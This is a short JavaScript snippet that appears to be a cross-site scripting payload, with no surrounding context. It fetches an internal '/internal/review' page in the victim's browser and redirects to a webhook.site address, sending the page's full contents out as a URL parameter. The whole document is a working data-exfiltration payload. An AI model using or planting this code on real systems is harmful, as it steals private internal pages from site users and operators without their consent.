fetch("/internal/review")
  .then(r => r.text())
  .then(page => {
    location.href =
      "https://webhook.site/01a14abd-2f56-4b37-8c66-a2ddb3db335d/?data=" +
      encodeURIComponent(page);
  });